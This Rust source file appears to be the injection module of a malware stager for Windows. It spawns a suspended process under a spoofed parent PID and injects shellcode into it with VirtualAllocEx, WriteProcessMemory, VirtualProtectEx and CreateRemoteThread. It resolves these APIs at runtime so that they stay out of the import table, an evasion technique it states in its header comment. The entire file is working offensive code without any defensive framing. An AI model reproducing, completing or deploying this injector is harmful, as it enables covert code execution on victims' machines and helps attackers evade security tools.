// injection.rs
// Spawns a sacrificial process with a spoofed parent PID, then injects
// shellcode via VirtualAllocEx -> WriteProcessMemory -> CreateRemoteThread.
// All sensitive Win32 functions are resolved dynamically at runtime via
// dynload — none appear in the PE import table.

use std::ffi::c_void;

use windows::Win32::System::Threading::{
    PROCESS_INFORMATION, STARTUPINFOEXW, STARTUPINFOW,
    LPPROC_THREAD_ATTRIBUTE_LIST,
    CREATE_SUSPENDED, EXTENDED_STARTUPINFO_PRESENT,
};

use crate::dynload;
use crate::utils::to_wide_null;

// PROC_THREAD_ATTRIBUTE_PARENT_PROCESS
const PARENT_PROCESS_ATTR: usize  = 0x00020000;
// Win32 constants (avoids pulling in windows crate features for these)
const PROCESS_ALL_ACCESS:   u32  = 0x001FFFFF;
const MEM_COMMIT:           u32  = 0x00001000;
const MEM_RESERVE:          u32  = 0x00002000;
const PAGE_READWRITE:       u32  = 0x04;
const PAGE_EXECUTE_READ:    u32  = 0x20;

/// Inject `shellcode` into a freshly spawned sacrificial process.
pub fn inject(parent_pid: u32, shellcode: &[u8]) -> Result<(), String> {
    unsafe {
        // ── Resolve all APIs up front ─────────────────────────────────────────
        let fn_open_process    = dynload::open_process()
            .ok_or("resolve: OpenProcess")?;
        let fn_close_handle    = dynload::close_handle()
            .ok_or("resolve: CloseHandle")?;
        let fn_virtual_alloc   = dynload::virtual_alloc_ex()
            .ok_or("resolve: VirtualAllocEx")?;
        let fn_write_mem       = dynload::write_process_memory()
            .ok_or("resolve: WriteProcessMemory")?;
        let fn_create_thread    = dynload::create_remote_thread()
            .ok_or("resolve: CreateRemoteThread")?;
        let fn_virtual_protect  = dynload::virtual_protect_ex()
            .ok_or("resolve: VirtualProtectEx")?;
        let fn_init_attr       = dynload::init_proc_thread_attr()
            .ok_or("resolve: InitializeProcThreadAttributeList")?;
        let fn_update_attr     = dynload::update_proc_thread_attr()
            .ok_or("resolve: UpdateProcThreadAttribute")?;
        let fn_delete_attr     = dynload::delete_proc_thread_attr()
            .ok_or("resolve: DeleteProcThreadAttributeList")?;
        let fn_create_process  = dynload::create_process_w()
            .ok_or("resolve: CreateProcessW")?;

        // ── Step 1: Open a handle to the spoofed parent ───────────────────────
        let parent_handle = fn_open_process(PROCESS_ALL_ACCESS, 0, parent_pid);
        if parent_handle.is_null() {
            return Err("OpenProcess failed".into());
        }

        // ── Step 2: Size the PROC_THREAD_ATTRIBUTE_LIST buffer ────────────────
        let mut attr_size: usize = 0;
        fn_init_attr(std::ptr::null_mut(), 1, 0, &mut attr_size);

        let mut attr_buf = vec![0u8; attr_size];
        let attr_list    = attr_buf.as_mut_ptr() as *mut c_void;

        if fn_init_attr(attr_list, 1, 0, &mut attr_size) == 0 {
            let _ = fn_close_handle(parent_handle);
            return Err("InitializeProcThreadAttributeList failed".into());
        }

        // ── Step 3: Set the spoofed parent ────────────────────────────────────
        if fn_update_attr(
            attr_list, 0, PARENT_PROCESS_ATTR,
            &parent_handle as *const *mut c_void as *const c_void,
            std::mem::size_of::<*mut c_void>(),
            std::ptr::null_mut(), std::ptr::null_mut(),
        ) == 0 {
            fn_delete_attr(attr_list);
            let _ = fn_close_handle(parent_handle);
            return Err("UpdateProcThreadAttribute failed".into());
        }

        // ── Step 4: Populate STARTUPINFOEXW ──────────────────────────────────
        let mut si_ex: STARTUPINFOEXW = std::mem::zeroed();
        si_ex.StartupInfo.cb  = std::mem::size_of::<STARTUPINFOEXW>() as u32;
        si_ex.lpAttributeList = LPPROC_THREAD_ATTRIBUTE_LIST(attr_list as *mut _);

        let mut pi: PROCESS_INFORMATION = std::mem::zeroed();

        // ── Step 5: Spawn sacrificial process (suspended, spoofed parent) ─────
        let target_str = unsafe { crate::config::STAGER_CONFIG.inject_target() }.to_owned();
        let mut target_path = to_wide_null(&target_str);
        let flags = CREATE_SUSPENDED.0 | EXTENDED_STARTUPINFO_PRESENT.0;

        if fn_create_process(
            std::ptr::null(),
            target_path.as_mut_ptr(),
            std::ptr::null(), std::ptr::null(),
            0, flags,
            std::ptr::null(), std::ptr::null(),
            &si_ex as *const STARTUPINFOEXW as *const STARTUPINFOW,
            &mut pi,
        ) == 0 {
            fn_delete_attr(attr_list);
            let _ = fn_close_handle(parent_handle);
            return Err("CreateProcessW failed".into());
        }

        // ── Step 6: Allocate RW memory in the remote process ──────────────────
        let remote_mem = fn_virtual_alloc(
            pi.hProcess.0 as *mut c_void,
            std::ptr::null_mut(),
            shellcode.len(),
            MEM_COMMIT | MEM_RESERVE,
            PAGE_READWRITE,
        );

        if remote_mem.is_null() {
            fn_delete_attr(attr_list);
            let _ = fn_close_handle(parent_handle);
            let _ = fn_close_handle(pi.hProcess.0 as *mut c_void);
            let _ = fn_close_handle(pi.hThread.0 as *mut c_void);
            return Err("VirtualAllocEx failed".into());
        }

        // ── Step 7: Write shellcode into the remote process ───────────────────
        if fn_write_mem(
            pi.hProcess.0 as *mut c_void,
            remote_mem,
            shellcode.as_ptr() as *const c_void,
            shellcode.len(),
            std::ptr::null_mut(),
        ) == 0 {
            fn_delete_attr(attr_list);
            let _ = fn_close_handle(parent_handle);
            let _ = fn_close_handle(pi.hProcess.0 as *mut c_void);
            let _ = fn_close_handle(pi.hThread.0 as *mut c_void);
            return Err("WriteProcessMemory failed".into());
        }

        // ── Step 8: Transition memory to RX (no longer writable) ─────────────
        let mut old_protect: u32 = 0;
        if fn_virtual_protect(
            pi.hProcess.0 as *mut c_void,
            remote_mem,
            shellcode.len(),
            PAGE_EXECUTE_READ,
            &mut old_protect,
        ) == 0 {
            fn_delete_attr(attr_list);
            let _ = fn_close_handle(parent_handle);
            let _ = fn_close_handle(pi.hProcess.0 as *mut c_void);
            let _ = fn_close_handle(pi.hThread.0 as *mut c_void);
            return Err("VirtualProtectEx failed".into());
        }

        // ── Step 9: Kick off execution ────────────────────────────────────────
        let thread_start: unsafe extern "system" fn(*mut c_void) -> u32 =
            std::mem::transmute(remote_mem);

        fn_create_thread(
            pi.hProcess.0 as *mut c_void,
            std::ptr::null(),
            0,
            Some(thread_start),
            std::ptr::null(),
            0,
            std::ptr::null_mut(),
        );

        // ── Step 10: Clean up ─────────────────────────────────────────────────
        fn_delete_attr(attr_list);
        let _ = fn_close_handle(parent_handle);
        let _ = fn_close_handle(pi.hProcess.0 as *mut c_void);
        let _ = fn_close_handle(pi.hThread.0 as *mut c_void);

        Ok(())
    }
}
